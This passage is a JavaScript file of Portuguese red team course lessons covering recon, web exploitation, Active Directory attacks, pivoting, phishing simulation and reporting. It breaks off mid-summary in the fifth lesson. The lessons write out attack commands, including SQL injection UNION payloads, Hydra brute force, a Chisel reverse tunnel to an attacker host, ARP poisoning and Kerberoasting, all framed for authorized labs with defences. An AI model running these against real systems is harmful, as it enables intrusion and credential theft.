/* Aulas completas (deep) — Red/Blue Team, IA, n8n, DevOps, Data Science */
const DEEP_CONTENT_10 = {
'rt-1': `<p><strong>Nesta aula, você vai aprender a planejar um teste de invasão profissional do início ao fim: a diferença entre hackear por curiosidade e simular um adversário real, o ciclo de vida do ataque, os frameworks que o mercado usa, os tipos de teste, e o limite legal e ético que protege você e o cliente no Brasil.</strong></p>
<h2>O que é um Red Team de verdade?</h2>

<p>Um amador comemora acesso a uma máquina; o profissional pergunta <strong>quanto tempo levei, o SOC percebeu, qual foi o caminho ao ativo crítico e como isso se mede em MITRE ATT&amp;CK?</strong> Red Team vende evidência, não adrenalina.</p>
<pre># Exemplo de escopo (Rules of Engagement - ROE) simplificado:
# Cliente: Empresa X (autorização assinada em 10/01/2026)
# Alvos permitidos: 203.0.113.10/32 (DMZ), app.empresa.com.br
# Fora do escopo:    IPv6, fornecedores, pessoas físicas, produção crítica
# Janela:            08h-18h, seg-sex; pausa imediata se houver instabilidade
# Contato 24h:       soc@empresa.com.br / telefone do gestor de crise
# Proibido:          apagar dados, DoS, exfiltração real, alterar logs
# Entrega:           relatório executivo + técnico + evidências com hash</pre>
<h2>O ciclo de vida: PADILE e Cyber Kill Chain</h2>
<p>A <strong>Cyber Kill Chain</strong> vai do reconhecimento à ação sobre o objetivo; o ciclo brasileiro (<strong>PADILE</strong>) detalha reconhecimento a reporting. Cada fase é uma chance de o defensor quebrar a cadeia.</p>
<ol>
<li><strong>Reconhecimento:</strong> coletar informação pública e técnica sem ainda atacar — domínios, pessoas, tecnologias, vazamentos.</li>
<li><strong>Escaneamento:</strong> mapear hosts vivos, portas abertas e serviços; é aqui que o <code>nmap</code> em laboratório entra.</li>
<li><strong>Enumeração:</strong> aprofundar versões, usuários, compartilhamentos, políticas.</li>
<li><strong>Exploração:</strong> obter o acesso inicial explorando uma falha real.</li>
<li><strong>Persistência:</strong> manter acesso mesmo após reboot ou troca de senha.</li>
<li><strong>Escalada:</strong> sair de usuário comum para administrador, local ou de domínio.</li>
<li><strong>Movimento lateral:</strong> usar a máquina conquistada como ponte para a rede interna.</li>
<li><strong>Exfiltração e Reporting:</strong> em pentest ético, provar acesso sem roubar dados reais; documentar tudo.</li>
</ol>
<pre># Laboratório isolado (nunca fora do escopo): varredura inicial ética
nmap -sn 192.168.56.0/24
# 192.168.56.10  hosts ativos na rede do lab

nmap -sS -sV -sC -p 22,80,443,8080 192.168.56.10
# -sS SYN stealth, -sV versão, -sC scripts seguros padrão

nmap -sS -p- --min-rate 5000 192.168.56.10 -oN portas.txt
# --min-rate acelera; -oN salva evidência para o relatório</pre>
<h2>Frameworks que o mercado realmente usa</h2>

<pre># Mapeando uma ação observada para MITRE ATT&amp;CK (exemplo de relatório):
# Ação: e-mail com anexo malicioso clicado por usuário de TI
# Técnica: T1566.001 Phishing: Spearphishing Attachment
# Fase:    Initial Access -> Execution -> Persistence
# Evidência: screenshot do e-mail, hash do anexo, log do EDR
# Mitigação: attach sandbox, macro bloqueada, MFA phishing-resistant
#
# Regra de ouro: SEMPRE anote técnica ATT&amp;CK + evidência + controle falho</pre>
<h2>Tipos de teste: black, gray e white box</h2>
<p>No <strong>black box</strong>, você recebe quase zero informação e simula o externo puro: descobre domínios por OSINT e começa do zero. No <strong>gray box</strong>, recebe credenciais de um usuário comum e testa o que ele enxerga. No <strong>white box</strong>, recebe código-fonte, arquitetura e acessos administrativos — é mais auditoria do que invasão. Um <strong>Red Team completo</strong> combina rede, web, física, pessoas e engenharia social conforme o objetivo de negócio pactuado. Analogia útil: black box é tentar entrar numa casa sem saber o endereço exato; white box é o engenheiro com a planta; gray box é o vizinho com a chave da garagem, mas não da porta principal.</p>
<p>Pergunte sempre o objetivo: <em>validar detecção</em>, <em>auditoria</em>, <em>sistema novo</em> ou <em>resposta do SOC</em>? Teste cego mede o SOC; avisado mede o caminho técnico — ambos válidos se escritos antes.</p>
<div class="tip">💡 Antes de qualquer comando, feche três perguntas por escrito: quais IPs e domínios estão no escopo, qual é a janela permitida e quem eu ligo se algo quebrar. Pentest profissional começa no papel, não no terminal.</div>
<h2>Legal e ético no Brasil: o limite que não se cruza</h2>
<p>Autorização <strong>por escrito</strong> e escopo assinado são obrigatórios: invadir sem autorização pode configurar crime (art. 154-A do CP); testar fora do escopo transfere o risco para você. Pela LGPD, nada de exfiltrar dado real — use registros sintéticos.</p>
<ul>
<li><strong>Escopo:</strong> liste ativos, limites, exclusões, janela e regra de parada.</li>
<li><strong>Autorização:</strong> assinatura de quem tem poder legal sobre os sistemas.</li>
<li><strong>Evidência:</strong> timestamp, comando executado, saída salva, hash do arquivo.</li>
<li><strong>Segurança operacional:</strong> se produção oscilar, pare, comunique e registre.</li>
</ul>
<div class="tip">⚠ Sinal de perigo: pedido verbal do tipo “pode testar aí, sem papel nenhum”. Sem documento, não há pentest — há invasão. Educação e laboratório são o lugar para aprender técnicas sem colocar sua liberdade em risco.</div>
<h2>Carreira e certificações: o mapa honesto</h2>
<p>O mercado valoriza prova prática: <strong>OSCP</strong> pelo exame mão na massa, <strong>CEH</strong> pela teoria conhecida de gestores e <strong>CRTO</strong> por operações Red Team. Trilha gratuita: <strong>TryHackMe, HackTheBox, labs próprios</strong> e PortSwigger Academy. Portfólio com relatório e evidência vale mais que certificado.</p>
<h2>Exercício proposto</h2>
<ol>
<li>Crie um ROE fictício com escopo, exclusões, janela e contato de emergência; inclua três itens proibidos.</li>
<li>Em lab isolado, rode <code>nmap -sn</code> e <code>nmap -sV</code> na sua VM-alvo e salve a saída datada.</li>
<li>Escolha duas técnicas MITRE ATT&amp;CK e escreva evidência esperada e mitigação para cada uma.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Red Team simula adversário real com objetivo, escopo e medição de detecção.</li>
<li>O ciclo vai do reconhecimento à exploração, persistência, escalada, movimento lateral e reporting.</li>
<li>MITRE ATT&amp;CK, PTES, OWASP WSTG e Kill Chain são mapas diferentes para perguntas diferentes.</li>
<li>Black, gray e white box mudam informação inicial, realismo e profundidade do teste.</li>
<li>No Brasil, autorização escrita, LGPD e proibição de exfiltrar dados reais são inegociáveis.</li>
<li>Carreira se constrói com laboratório, evidência, relatório e certificações práticas como OSCP e CRTO.</li>
</ul>`,
'rt-2': `<p><strong>Nesta aula, você vai aprender a fazer reconhecimento passivo e ativo com método: OSINT de domínios e pessoas, enumeração DNS e de subdomínios, descoberta de hosts e serviços com nmap em laboratório, ferramentas de fuzzing e proxy, e a documentação que separa o amador clicks do pentester profissional.</strong></p>
<h2>Reconhecimento passivo: aprender sem tocar o alvo</h2>
<p>Reconhecimento passivo é coletar inteligência de fontes públicas, sem enviar pacotes ao alvo — a fase mais silenciosa e valiosa: um subdomínio esquecido ou um certificado público valem mais que mil pacotes barulhentos. É o <em>detetive que lê o prédio inteiro antes de encostar na porta</em>.</p>
<pre># Fontes passivas clássicas (domínio fictício, use só em lab/OSINT público)
whois empresa-lab.example
# mostra registrante, servidores DNS, contatos administrativos

dig empresa-lab.example A
dig empresa-lab.example MX
nslookup -type=TXT empresa-lab.example

# crt.sh: certificados públicos revelam subdomínios esquecidos
# Acesse: https://crt.sh/?q=%25.empresa-lab.example
# Procure por: vpn., dev., homolog., api-old.</pre>
<pre># Descoberta de subdomínios e e-mails (passivo/baixo ruído)
subfinder -d empresa-lab.example -o subdominios.txt
# rápido e passivo: usa fontes públicas de DNS

theHarvester -d empresa-lab.example -b all -f resultado.html
# -b all: fontes variadas (Google, Bing, LinkedIn público, etc.)

# Google dorking (pesquisa avançada, ética e pública):
# site:empresa-lab.example inurl:admin
# site:empresa-lab.example filetype:pdf
# "empresa-lab.example" "@empresa-lab.example"</pre>
<h2>Pessoas, vazamentos e código público</h2>

<ul>
<li><strong>LinkedIn:</strong> organograma, tecnologias, gestores de TI e segurança.</li>
<li><strong>GitHub/GitLab públicos:</strong> secrets, código antigo, endpoints esquecidos.</li>
<li><strong>Shodan/Censys:</strong> dispositivos expostos no mundo com banner e porta.</li>
<li><strong>Vazamentos agregados:</strong> indicar risco sem expor as senhas encontradas.</li>
</ul>
<pre># Triagem rápida de exposição (apenas consulta pública, sem escanear)
# shodan.io -> pesquise: hostname:empresa-lab.example
# Observe: portas 22, 443, 8080 expostas, banners com versão antiga,
#          certificados expirados, câmeras e painéis esquecidos.

# Have I Been Pwned (consulta manual do e-mail corporativo):
# https://haveibeenpwned.com -> usuário@empresa-lab.example
# Anote: fonte do vazamento, data e tipo de dado (sem reproduzir senhas)</pre>
<h2>Reconhecimento ativo: quando você finalmente bate na porta</h2>
<p>Ativo significa enviar tráfego ao alvo — só <strong>dentro do escopo</strong>, idealmente em laboratório. Sequência profissional: hosts vivos, portas, serviços/versões, enumeração dirigida. Um <code>nmap</code> bem usado responde: o host existe, o que escuta e qual versão fala.</p>
<pre># Laboratório: rede isolada 192.168.56.0/24 com VM alvo conhecida
nmap -sn 192.168.56.0/24
# -sn: ping sweep (sem portas); lista hosts ativos

nmap -sS -p- --min-rate 5000 192.168.56.10 -oN todas-portas.txt
# -sS SYN scan (TCP), -p- todas as 65535, --min-rate acelera

nmap -sV -sC -p 22,80,443,8080 192.168.56.10 -oN servicos.txt
# -sV versão do serviço, -sC scripts seguros padrão do Nmap

nmap --script vuln -p 443 192.168.56.10
# checagem de vulnerabilidades conhecidas (usar com cautela no lab)</pre>
<pre># Rede local e serviços legados (somente lab autorizado)
arp-scan -l
# MACs e IPs na LAN; útil para inventário do laboratório

smbclient -L //192.168.56.10 -N
# lista compartilhamentos SMB sem senha (legado perigoso se exposto)

curl -I http://192.168.56.10/
curl -k https://192.168.56.10/admin
# headers revelam servidor, cookies, redirects e tecnologias</pre>
<h2>O arsenal essencial — e quando cada ferramenta entra</h2>
<p>Nenhuma ferramenta substitui raciocínio, mas cada uma acelera uma etapa. <strong>Recon:</strong> theHarvester, subfinder, httpx e amass coletam superfície. <strong>Scan:</strong> nmap é preciso; masscan é dez vezes mais rápido em faixas enormes, ao custo de ruído. <strong>Web:</strong> ffuf faz fuzzing de diretórios e parâmetros; gobuster é clássico para diretórios; nikto faz varredura de configuração. <strong>Proxy:</strong> Burp Suite intercepta e repete requisições — a bancada do pentester web. <strong>Exploração:</strong> searchsploit consulta a base do Exploit-DB; Metasploit orquestra módulos, mas entender o payload vale mais que apertar enter.</p>
<pre># Fuzzing em laboratório
ffuf -u http://192.168.56.10/FUZZ -w common.txt -mc 200,301,403
gobuster dir -u http://192.168.56.10 -w common.txt -t 20
cat subdominios.txt | httpx -title -status-code -tech-detect</pre>
<div class="tip">💡 80% de um pentest de sucesso é reconhecimento: mais OSINT antes do primeiro pacote, menos ruído e mais chance de achar o caminho esquecido.</div>
<h2>Documentando: a parte que separa amador de profissional</h2>
<p>Sem evidência, achado é opinião. Documente <strong>tudo</strong> com timestamp: comando, host, porta, versão e saída bruta. Organize por <em>host → serviço → evidência → hipótese</em>. O relatório tem resumo executivo sem jargão e parte técnica com reprodução, CVSS, impacto e remediação.</p>
<pre># Organização de evidências (boa prática de laboratório)
mkdir -p evidencias/$(date +%F)-pentest-lab
nmap -sV 192.168.56.10 -oN evidencias/$(date +%F)-pentest-lab/nmap.txt
nmap -sV 192.168.56.10 -oX evidencias/$(date +%F)-pentest-lab/nmap.xml
sha256sum evidencias/$(date +%F)-pentest-lab/* &gt; hashes.txt
# hashes provam integridade da evidência entregue ao cliente</pre>
<div class="tip">⚠ Escanear faixa que não é sua, mesmo “só para ver”, pode ser interpretado como sondagem hostil e violar a lei. Se o IP não está no escopo escrito, ele não existe para você.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Escolha um domínio fictício de laboratório e monte um inventário passivo: subdomínios via subfinder, registros DNS via dig e certificados via crt.sh.</li>
<li>Na sua rede doméstica isolada, rode <code>nmap -sn</code> e <code>nmap -sV</code> nas suas VMs, salve em arquivo e identifique um serviço desnecessário exposto.</li>
<li>Escreva uma página de evidência no formato host, serviço, versão, comando, saída e hipótese de risco.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Reconhecimento passivo usa fontes públicas e não toca o alvo: DNS, certificados, GitHub, LinkedIn e vazamentos.</li>
<li>Google dorking, subfinder e theHarvester revelam subdomínios e pessoas esquecidas.</li>
<li>Reconhecimento ativo exige escopo: ping sweep, varredura de portas e identificação de serviços com nmap.</li>
<li>ffuf, gobuster, httpx, nikto e Burp Suite cobrem fuzzing, sondagem web e interceptação.</li>
<li>Documentar comando, timestamp, saída e hash transforma observação em evidência auditável.</li>
</ul>`,
'rt-3': `<p><strong>Nesta aula, você vai aprender a explorar falhas web reais com método OWASP: detecção e extração segura de SQL Injection em laboratório, XSS refletido e armazenado, força bruta e credential stuffing, upload malicioso, IDOR e a escalada horizontal versus vertical — sempre com autorização, evidência e remediação, nunca contra sistemas de terceiros.</strong></p>
<h2>A mentalidade do teste web: hipótese, prova, impacto</h2>

<p>O fluxo profissional combina <strong>Burp Suite</strong> para interceptar e repetir requisições, <strong>OWASP WSTG</strong> como checklist e laboratórios como PortSwigger Academy e DVWA para praticar sem risco. Antes de automatizar, entenda manualmente: sqlmap antes de entender UNION é como usar furadeira sem saber o que é parede.</p>
<pre># Laboratório local: DVWA ou PortSwigger Web Security Academy
# Exemplo manual de detecção booleana (entender antes de automatizar):
#   /produto?id=1'            -&gt; erro de SQL? sinal de injeção
#   /produto?id=1 AND 1=1     -&gt; página normal
#   /produto?id=1 AND 1=2     -&gt; página vazia? provável booleana

# sqlmap em alvo de LABORATÓRIO autorizado:
sqlmap -u "http://192.168.56.20/vulnerabilities/sqli/?id=1" --batch --dbs
sqlmap -u "http://192.168.56.20/vulnerabilities/sqli/?id=1" -D dvwa --tables

# Interrompa e documente ao obter a PRIMEIRA prova; não despeje dados reais.</pre>
<h2>SQL Injection: da detecção à extração mínima</h2>
<p>SQL Injection acontece quando entrada do usuário é concatenada em uma query SQL sem parametrização. O atacante fecha a string, adiciona lógica e troca o significado da consulta. Em laboratório, a progressão didática é: <strong>erro → booleano → UNION → extração</strong>. Com UNION, você combina sua consulta com outra e escolhe colunas para exibir. Paralelamente, aprenda a defesa que o relatório deve propor: <strong>prepared statements/parametrização</strong>, ORM com binds, menor privilégio do usuário do banco e mensagens de erro genéricas.</p>
<pre># UNION conceitual (somente lab): descobrir número de colunas
produtos?id=1 UNION SELECT NULL,NULL,NULL--
produtos?id=1 UNION SELECT NULL,username,password FROM users--

# Sempre prefira a prova mínima:
# - Obter UM registro sintético de laboratório já prova o impacto.
# - Nunca dump de banco real de cliente; mascare dados no relatório.

# Defesa a recomendar (código conceitual seguro):
# db.query('SELECT nome FROM produtos WHERE id = ?', [id])
# Nunca: 'SELECT ... WHERE id = "' + id + '"'</pre>
<h2>XSS: quando o navegador executa o atacante</h2>
<p>Cross-Site Scripting é a falha em tratar dado como código. No <strong>refletido</strong>, o payload volta na resposta imediata (ex.: termo de busca). No <strong>armazenado</strong>, grava no banco (comentário, perfil) e executa para quem visualizar — muito mais grave. No <strong>DOM-based</strong>, o JavaScript do próprio front lê uma fonte insegura e escreve no HTML. O impacto vai de alerta em tela até roubo de sessão quando o cookie não tem <code>HttpOnly</code> — conceitos que você demonstra em laboratório com alertas inofensivos, nunca exfiltrando cookies reais de clientes para coletor externo.</p>
<h2>Credenciais: força bruta, stuffing e por que a defesa é MFA</h2>
<p>Força bruta testa senhas contra um serviço; <strong>credential stuffing</strong> reutiliza vazamentos de outros sites. Em laboratório fechado, ferramentas como Hydra ensinam o mecanismo e a telemetria que deve gerar alerta. Em cliente real, ataque de senha sem janela e teto definidos é irresponsabilidade: pode travar contas e gerar indisponibilidade. A remediação séria é <strong>MFA, bloqueio progressivo, senhas únicas via cofre, detecção de stuffing e política de vazamento</strong>.</p>
<pre># LABORATÓRIO isolado apenas (VM sua, rede fechada):
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.30 -t 4
# -t 4: poucas threads para não derrubar o lab; documente cada tentativa

hydra -L usuarios-lab.txt -P senhas-lab.txt 192.168.56.30 http-post-form   "/login:user=^USER^&amp;pass=^PASS^:credenciais invalidas"

# Defesa a entregar: MFA + rate limit + alerta em N falhas + cofre de senhas</pre>
<h2>Upload malicioso, IDOR e escalada de privilégio</h2>
<p>Upload é crítico porque mistura arquivo, servidor e execução. Em laboratório, estude como validações ingênuas falham: checar só extensão, só Content-Type declarado ou só magic bytes. Um arquivo pode se chamar <code>foto.png</code> e conter código; um servidor desconfigurado pode executar o arquivo enviado. A defesa correta: armazenar fora do webroot, renomear, validar tipo real, servir com <code>Content-Disposition</code> seguro e nunca executar upload.</p>
<p><strong>IDOR</strong> (Insecure Direct Object Reference) é trocar o ID e acessar dado alheio: <code>/api/faturas/1234</code> é sua, <code>/api/faturas/1235</code> não deveria ser. Teste sempre autorização no servidor, não só esconder o botão no front-end. <strong>Escalada vertical</strong> é usuário comum virar admin; <strong>horizontal</strong> é acessar conta do mesmo nível. São falhas distintas, com CVSS e remediação distintas — confundi-las no relatório denuncia imaturidade.</p>
<pre># IDOR em laboratório: duas contas sintéticas A e B
GET /api/faturas/1001   (cookie da conta A) -&gt; 200, fatura de A: OK
GET /api/faturas/1002   (cookie da conta A) -&gt; 200, fatura de B: IDOR!
GET /api/faturas/1002   (cookie da conta A) -&gt; 403 esperado após correção

# Upload seguro: checklist de remediação
# 1) salvar fora do webroot com nome aleatório
# 2) validar magic bytes + reencodar imagem
# 3) servir como download, nunca executar
# 4) antivírus/sandbox no arquivo enviado</pre>
<div class="tip">💡 Burp Suite Repeater é sua bancada: capture, modifique, repita. Noventa por cento das falhas web são provadas ali, manualmente, antes de você precisar de qualquer ferramenta automatizada.</div>
<div class="tip">⚠ Payload que rouba cookie, despeja banco ou cria conta é excesso em cliente real. A prova mínima que demonstra impacto já basta — e preserva você juridicamente.</div>
<h2>Exercício proposto</h2>
<ol>
<li>No PortSwigger Academy ou DVWA, prove uma SQL Injection booleana manualmente e depois com sqlmap apenas no lab; salve antes e depois.</li>
<li>Crie três payloads XSS didáticos inofensivos e teste refletido versus armazenado, anotando onde o encoding falhou.</li>
<li>Monte uma matriz IDOR com duas contas de laboratório e documente qual controle de autorização deveria existir.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>OWASP WSTG organiza o teste web em hipóteses prováveis, prova mínima e impacto de negócio.</li>
<li>SQL Injection nasce de concatenação de query; defesa é parametrização e menor privilégio.</li>
<li>XSS refletido, armazenado e DOM exploram saída sem encoding; CSP e HttpOnly mitigam.</li>
<li>Hydra ensina força bruta em lab; defesa real é MFA, rate limit e alerta.</li>
<li>Upload seguro nunca executa arquivo do usuário; IDOR exige autorização no servidor.</li>
</ul>`,
'rt-4': `<p><strong>Nesta aula, você vai aprender como o adversário se move depois da primeira máquina: pivoting com proxy SOCKS e túneis, MITM e envenenamento de resolução, o ecossistema Active Directory (Kerberoasting, AS-REP Roasting, Pass-the-Hash e BloodHound), e a escalada de privilégio em Linux e Windows em laboratório autorizado.</strong></p>
<h2>Pivoting: a máquina conquistada vira ponte</h2>
<p>Cenário clássico: você comprometeu um servidor na DMZ, mas o banco de dados está numa rede interna sem rota direta da internet. O atacante não desiste; ele usa a máquina comprometida como <strong>ponte</strong>. Isso é pivoting. A analogia certeira: você entrou no saguão do prédio, mas o cofre fica num andar trancado — a máquina do saguão vira escada, elevador e esconderijo. Para o defensor, pivoting é exatamente o sinal de que a segmentação falhou: um host comprometido não deveria alcançar tudo.</p>
<pre># SSH como proxy SOCKS a partir da máquina autorizada (lab)
ssh -D 1080 -N -f usuario@192.168.56.40
# -D 1080 abre SOCKS5 local; -N não executa comando remoto

# Roteando ferramentas pelo túnel (proxychains configurado):
proxychains nmap -sT -p 22,80,443,3306 10.10.5.0/24
# -sT full connect funciona via SOCKS; SYN scan precisa de permissão especial

proxychains curl -s http://10.10.5.15:8080/admin
# Apenas redes do laboratório/escopo; documente cada salto</pre>
<pre># Alternativa com túnel HTTP reverso (Chisel) — conceito de lab:
# Atacante:  chisel server -p 8000 --reverse --tls-key key.pem
# Vítima:    chisel client atacante:8000 R:socks
# SOCKS local: 127.0.0.1:1080

# Defesa a recomendar:
# - DMZ não inicia conexão para LAN; firewall default-deny
# - microsegmentação por aplicação e identidade
# - proxy de saída com allowlist; alertar em túneis longos</pre>
<h2>MITM e Responder: o atacante vira o meio do caminho</h2>

<pre># Laboratório isolado com duas VMs e um gateway virtual:
ettercap -T -q -M arp:remote /192.168.56.50// /192.168.56.1/
# -T interface texto, -M arp:remote = MITM ativo no lab

# Wireshark no lab: observe o ARP poisoning
# Filtro: arp.opcode == 2
# Responder (conceitual): captura hashes quando a vítima tenta resolver nome errado

# Hardening a entregar no relatório:
# SMB signing required, LLMNR/NBT-NS off, 802.1X, DAI no switch</pre>
<h2>Active Directory: onde o Red Team corporativo vive</h2>

<pre># Conceitos e coleta em LAB de AD (ambiente isolado tipo GOAD):
# Kerberoasting: solicitar TGS de contas de serviço e testar força offline
GetUserSPNs.py -request -dc-ip 192.168.56.60 lab.local

# AS-REP Roasting: identificar contas sem pre-auth DONT_REQUIRE_PREAUTH
GetNPUsers.py lab.local/ -usersfile usuarios.txt -dc-ip 192.168.56.60

# BloodHound (coleta no lab):
# SharpHound --zipfilename bloodhound-lab.zip
# Resultado: usuario comum -&gt; GenericAll -&gt; grupo -&gt; Domain Admin</pre>
<div class="tip">💡 BloodHound não ataca ninguém; ele desenha o mapa. A habilidade do pentester é transformar o caminho mais curto do grafo em prova controlada, e a do defensor é cortar arestas: remover GenericWrite, trocar senhas de serviço longas e auditar quem pode o quê.</div>
<h2>Escalada de privilégio Linux: enumeração antes de exploit</h2>
<p>Escalação não é mágica: é <strong>enumeração sistemática</strong>. O atacante pergunta o que um usuário comum pode executar, quais binários têm SUID, quais serviços rodam como root, quais jobs de cron graváveis por ele existem e qual kernel está rodando. Ferramentas como LinPEAS automatizam a coleta, mas quem entende o relatório encontra o caminho. O GTFOBins cataloga como binários legítimos permitidos pelo sudo podem virar shell. Em produção, cada item é uma falha de hardening que o relatório deve mapear para uma correção concreta.</p>
<pre># Enumeração Linux em VM de laboratório sua:
id; uname -a
sudo -l
# sudo -l revela binários permitidos; compare com GTFOBins

find / -perm -4000 -type f 2&gt;/dev/null
# binários SUID: cada um é candidato a abuso se configurado mal

ls -la /etc/cron.d/
cat /etc/crontab
# cron gravável por usuário comum = execução como root agendada

./linpeas.sh | head -n 200
# LinPEAS resume vetores; valide manualmente antes de qualquer ação</pre>
<h2>Escalada Windows: serviços, tarefas e LSASS</h2>
<p>No Windows, os vetores clássicos são serviços mal configurados (binário gravável, caminho sem aspas), tarefas agendadas como SYSTEM, políticas AlwaysInstallElevated, credenciais antigas em arquivos de configuração e a memória do <strong>LSASS</strong>, que guarda material de autenticação enquanto a sessão está ativa. Ferramentas como WinPEAS fazem a primeira varredura. A defesa moderna passa por Credential Guard, LAPS, restringir quem pode fazer logon interativo e monitorar acesso ao LSASS com EDR — tudo registrável como recomendação priorizada.</p>
<pre># Windows lab (conceitos de enumeração, sem coleta em máquina alheia):
whoami /priv
systeminfo | findstr /B /C:"OS Version" /C:"Hotfix"
# versão + hotfixes ausentes alimentam busca de CVE aplicável

sc query state= all
# serviços fora da pasta do sistema merecem revisão de permissão do binário

# Defesa: LSASS Protection + Credential Guard, LAPS, EDR vigiando lsass.exe</pre>
<div class="tip">⚠ Dump de LSASS, kerberoasting e roasting só fazem sentido em laboratório ou com autorização contratual explícita. Fora disso, material de autenticação é dado sensível e a posse já é problema.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Em rede de laboratório, monte um pivoting SSH SOCKS entre duas VMs e documente um salto alcançado somente via túnel.</li>
<li>Suba um AD de laboratório, colete com BloodHounde identifique o caminho mais curto de um usuário comum a Domain Admin.</li>
<li>Numa VM Linux sua, rode a enumeração de SUID, sudo -l e cron e produza uma lista de correções de hardening.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Pivoting usa a máquina comprometida como ponte para redes inalcançáveis; segmentação é a defesa estrutural.</li>
<li>MITM por ARP spoofing e Responder exploram protocolos legados; SMB assinado e LLMNR off mitigam.</li>
<li>Kerberoasting, AS-REP Roasting e Pass-the-Hash escalam dentro do AD a partir de um usuário comum.</li>
<li>BloodHound transforma o AD em grafo e revela caminhos curtos até Domain Admin.</li>
<li>Escalada Linux e Windows começa por enumeração: sudo, SUID, cron, serviços e LSASS.</li>
</ul>`,
'rt-5': `<p><strong>Nesta aula, você vai aprender como adversários reais exploram pessoas e depois mantêm posição: spear phishing e pretexting com frameworks de simulação, baiting e quid pro quo, persistência e cobertura, exfiltração ética em pentest, a anatomia do relatório profissional e os caminhos de carreira em segurança ofensiva e bug bounty.</strong></p>
<h2>Engenharia social: hackear o vetor humano</h2>

<h2>Spear phishing, pretexting, baiting e quid pro quo</h2>
<p><strong>Spear phishing</strong> é phishing personalizado com OSINT: nome do gestor, projeto atual, fornecedor real. O e-mail imita o portal corporativo ou traz anexo convincente. Ferramentas de simulação como <strong>GoPhish</strong> permitem medir taxa de clique e abertura em ambiente autorizado, com treinamento posterior em vez de punição. <strong>Pretexting</strong> é inventar uma história (suporte de TI, auditoria, banco) para pedir informação — nunca peça senha fora de um teste autorizado e roteirizado. <strong>Baiting</strong> explora curiosidade com um USB “perdido”. <strong>Quid pro quo</strong> troca um favor (ajuda com um problema) por acesso.</p>
<pre># GoPhish em laboratório (simulação autorizada, sem coleta de senhas reais):
# 1) Subir campanha apenas para lista de e-mails de TREINAMENTO pactuada
# 2) Página de destino: apenas aviso "você clicou em simulação", sem login real
# 3) Medir: enviados, abertos, clicados, anexos abertos, reportados

# Indicadores para TREINAR a vítima a reconhecer:
# - domínio quase igual (rnicrosoft, empresa-suporte@externo)
# - urgência artificial: "sua conta será suspensa em 24h"
# - anexo inesperado (.iso, .html, .zip com senha no corpo)
# - pedido de senha ou código 2FA (TI legítima NUNCA pede senha)</pre>
<h2>Do clique ao foothold: o que acontece depois</h2>
<p>Um clique vira foothold quando o código roda na máquina da vítima. A partir daí o adversário busca persistência (sobreviver a reboot), escalada (virar SYSTEM/root), movimento lateral e exfiltração. Para o Red Team, cada etapa deve respeitar o ROE: nada de instalar backdoor real em produção de cliente sem cláusula expressa, nada de coletar segredos pessoais da caixa de entrada. Provar execução com um arquivo inofensivo, um beacon para servidor do tester ou um marcador de texto basta — e é eticamente superior.</p>
<pre># Marcador inofensivo de execução (laboratório/ambiente de teste):
echo "PENTEST-LAB executado em $(hostname) por $(whoami)" &gt; /tmp/marcador-pentest.txt
cat /tmp/marcador-pentest.txt
sha256sum /tmp/marcador-pentest.txt

# Evidência ideal: usuário, host, horário, processo pai (ex.: Outlook -&gt; powershell)
# Processo filho de Word/Excel/PowerPoint = sinal clássico de macro maliciosa</pre>
<h2>Pós-exploração: persistência, cobertura e exfiltração</h2>
<p><em>Persistência</em> em Linux passa por cron, serviços systemd e chaves de autostart; no Windows, por Run keys, tarefas agendadas, serviços e DLL hijacking. <em>Cobertura</em> significa apagar rastros — em pentest, você <strong>documenta</strong> que conseguiria apagar e não apaga: destruir evidência de cliente é dano. <em>Exfiltração</em> real pode usar DNS tunneling ou HTTPS para nuvem externa; em pentest ético, você prova o canal com um arquivo sintético e para. A fronteira é simples: <strong>provar o caminho, não roubar o destino</strong>.</p>
<pre># Canais de exfiltração que o Blue Team deve monitorar (conceitual):
# - DNS: consultas longas e codificadas, volume anormal por host
# - HTTPS: beacon periódico para domínio recém-registrado, JA3 estranho
# - ICMP: pacotes incomuns em rede que não deveria usá-lo
# - Uploads grandes para serviços de armazenamento pessoal

# Wireshark (filtro de laboratório) para estudar DNS tunneling:
# dns.qry.name contains "tunnel" or dns.txt
# Objetivo defensivo: alertar em volume e entropia de subdomínios</pre>
<h2>O relatório profissional: o entregável real</h2>

<pre># Estrutura mínima de UM achado bem escrito:
# Título: SMBv1 habilitado em 14 estações (CVSS 8.8)
# Evidência: nmap --script smb-protocols -p 445 192.168.56.80 (anexo lab)
# Impacto: movimento lateral facilitado, risco de ransomware wormável
# Remediação: desabilitar SMBv1 via GPO; validar com novo scan
# Prioridade: P1 (antes do próximo ciclo de patches); dono: Infra/AD</pre>
<div class="tip">💡 Phishing bem-sucedido em simulação não é motivo de vergonha para o funcionário — é evidência de que treinamento, filtro de e-mail e MFA resistente a phishing precisam melhorar. Culpar a pessoa é perder a lição.</div>
<h2>Carreira: do SOC ao bug bounty</h2>
<p>A trilha realista costuma começar na defesa: <strong>SOC analyst ou help desk com curiosidade</strong>, depois pentest júnior, pleno (OSCP abre portas) e Red Team lead. O <strong>bug bounty</strong> (HackerOne, Bugcrowd) paga de valores pequenos a prêmios grandes por bugs críticos, sempre dentro das regras de cada programa — ler o escopo do programa é tão importante quanto achar o bug. PortSwigger Academy gratuita é a melhor faculdade web disponível: cubra SQLi, XSS, SSRF, JWT e controle de acesso antes de mirar recompensas.</p>
<div class="tip">⚠ Bug bounty fora do escopo publicado, mesmo “sem má intenção”, é invasão. Programas pagam por bug dentro das regras escritas; fora delas, você é o problema, não o pesquisador.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Monte em laboratório uma campanha GoPhish de treinamento com página de aviso sem coleta de credenciais e meça abertura, clique e reporte.</li>
<li>Escreva uma página de achado completa (título, CVSS, evidência, impacto, remediação, dono e prazo) para um serviço SMBv1 de lab.</li>
<li>Resolva três laboratórios da PortSwigger Academy (um de SQLi, um de XSS e um de controle de acesso) e documente a defesa de cada um.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Engenharia social explora confiança, urgência e autoridade — é o vetor inicial mais comum.</li>
<li>Spear phishing usa OSINT; pretexting, baiting e quid pro quo são variações do mesmo princípio.</li>
